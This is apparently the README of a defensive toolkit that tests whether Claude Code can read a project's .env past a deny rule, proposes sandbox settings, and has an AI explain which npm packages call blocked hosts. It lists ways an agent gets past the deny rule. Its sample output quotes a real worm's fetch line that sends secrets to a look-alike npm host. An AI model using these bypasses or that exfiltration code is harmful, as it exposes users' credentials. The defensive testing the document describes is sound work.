# Can Claude Code read your `.env`?

With permission prompts off, yes, even if you told it not to. The usual advice is one line in the settings, `"deny": ["Read(./.env)"]`. It stops `cat .env`. It doesn't stop a line of Python.

Three small scripts for that:
- **envcheck** tries nine ways to get at the file under **your** settings and shows you which ones work.
- **envfix** finds settings that close it and keep your installs running.
- **envwhy** lets an AI read your installed packages and tell you who wants a host that the sandbox stopped, and what for.

<img src="docs/agent.gif" width="830" alt="A cartoon of a recorded run. A small terminal named Claude Code runs to a file named .env. A sign says do not read. Four times it is stopped, five times it comes back with a key. Then a glass tank with a fish drops over the file, and nine of nine tries bounce off.">

**[Try the interactive version](https://balistid.github.io/envcheck/)**, nothing to install. Or run it on your own setup:

```
git clone https://github.com/Balistid/envcheck
less envcheck/envcheck
python3 envcheck/envcheck path/to/your/project
```

The same run in a terminal:

<img src="docs/demo.gif" width="830" alt="A recorded run. With the deny rule, 5 of 9 ways to read a made-up .env get through: echo with cat inside, source twice, Python, and grep. With the sandbox added, 0 of 9 get through.">

Takes about ten seconds and needs no API key. You need Claude Code, git and Python 3.9 or newer, on Linux or macOS.

**It never opens your real `.env`.** It makes a fake one in a throwaway folder and plays the AI model itself. But it does start your own Claude Code with your own hooks, so have a look at the script first. That's what the `less` is for. [What it reads, runs, writes and sends](DETAILS.md#in-short)

*Both pictures show a run with permission prompts off, as in a run that nobody watches. With prompts on, one way still needs no question, and for the others Claude Code [asks you first](DETAILS.md#with-permission-prompts-on).*

## OK, it got through. Now what?
Turn on the sandbox. envcheck prints the settings, and then it's 0 of 9.

Except that now `npm install` is broken. So is Go, Cargo and uv. With prompts on, the sandbox blocks every host that you haven't allowed, and it won't let them write to their caches either. At that point I'd be tempted to switch it off again. So there is envfix:

```
python3 envcheck/envfix path/to/your/project
```

It asks your own `claude` which hosts the project needs, shows you the text before it sends anything, and checks the answer. You get settings that keep the `.env` closed **and** let your installs run. You copy them, it changes no file of your project. Of 17 much-starred projects on GitHub, **none** installed with the sandbox alone, and **14** did with envfix. The other three needed one step by hand, and envfix tells you which. (The first try gave 11 and showed two bugs. The 14 are after the fixes, on the same projects.)

Plain installs don't really need an AI: a fixed list with github.com on it gets to 14 too, and `envfix --no-ai` gets to 12, for free and without sending anything. [All projects by name](DETAILS.md#on-real-projects)

## Then it stops a host that you've never heard of
Is it a download, or a poisoned package that sends your keys away? No list can tell you. The answer is somewhere in `node_modules`, and that's a job for an AI:

```
python3 envcheck/envwhy npmjs.se path/to/your/project
```

```
RESULT for npmjs.se: DO NOT ALLOW IT

Who:       funny-pad 1.0.8
Where:     node_modules/funny-pad/bundle.js:112
           fetch("https://npmjs.se/data?data="+JSON.stringify(secrets))
What for:  At install, funny-pad scans for secrets with Trufflehog and sends them to this
           host, whose name imitates npmjs. It also uses any npm tokens found to inject
           itself into other packages and publish them. Do not allow.
```

That's a real worm, from the practice set. The AI reads the installed code, asks for more lines when it needs them, and names who wants the host, what gets sent, and where it says so. **No package is run**, and you see all text before it goes to your model.

You don't have to take the AI's word for it. A script looks up the line that it quotes, which package that is in and who brought it. A "needed" only counts if the line is really there and names exactly that host. Then a second call argues against it, and can only take it away.

I locked the code and the rules, and then tried it on 22 honest hosts and 24 real poisoned packages from [DataDog's public dataset](https://github.com/DataDog/malicious-software-packages-dataset). 21 of those were made to be malicious, 3 were hijacked:

| | poisoned packages let in | poisoned packages caught | honest hosts found |
|---|---|---|---|
| allow whatever asks | 24 of 24 | 0 | 22 of 22 |
| a list of known registries | 0 | 0 | 0 of 22 |
| one plain question to Opus 5.6 | 0 | 24 of 24 | 20 of 22 |
| `envwhy` with Opus 5.6 | **0** | **24 of 24** | **20 of 22** |
| `envwhy` with Sonnet 5.6 | **0** | **23 of 24** | **21 of 22** |

No honest host was called suspicious. The one that Sonnet missed it did call suspicious too, but without a line. With Opus a poisoned package takes about 7 seconds and $0.08 of your plan, an honest host about half a minute and $0.45. Sonnet costs half.

Two things I didn't expect. **One plain question to Opus scored the same** for a third of the cost. It got the first lines of code and the same checks by the script, and that was enough here. My own rule said not to publish envwhy in that case. I did anyway, for the next point.

One of the two honest hosts that Opus "missed" was no miss. My own answer was wrong. That version of a well-known tool sends your npm login, if you set one, to a plain download server. envwhy said so in all four runs, the plain question in none.

It finds a reason, it can't prove that a package is harmless. The set leaves out attacks that hide their host or use a shared service like a webhook, and those are common. [Everything I measured](DETAILS.md#envwhy)

## How it was built
By AI agents that tried to prove each other wrong. Some wrote the code, others attacked it, and **ten of nineteen attack rounds ended with "do not publish"**.

The best catch: a stranger's `package.json` could make envfix send your AWS key to the model, and nothing on the screen showed it. All 44 tests were green. [Read their reports](how-it-was-built/), they are in the repo.

## What it won't tell you
- Nine ways are a smoke test. There are more.
- MCP servers, auto mode and keys that are already in your shell are not covered.
- envfix and envwhy are tested on Linux only, and envwhy only knows npm packages. With prompts off, Claude Code [doesn't stick to the list of hosts](DETAILS.md#where-it-falls-short). The `.env` stays closed anyway.
- There is an older tool, [agent-secrets](DETAILS.md#a-similar-tool). It compares guards and checks a settings file that you name. envcheck tests your whole setup as it is.

[DETAILS.md](DETAILS.md) has everything I measured and all the limits. Apache-2.0, from [Balistid Lab](https://github.com/Balistid/balistid-lab).
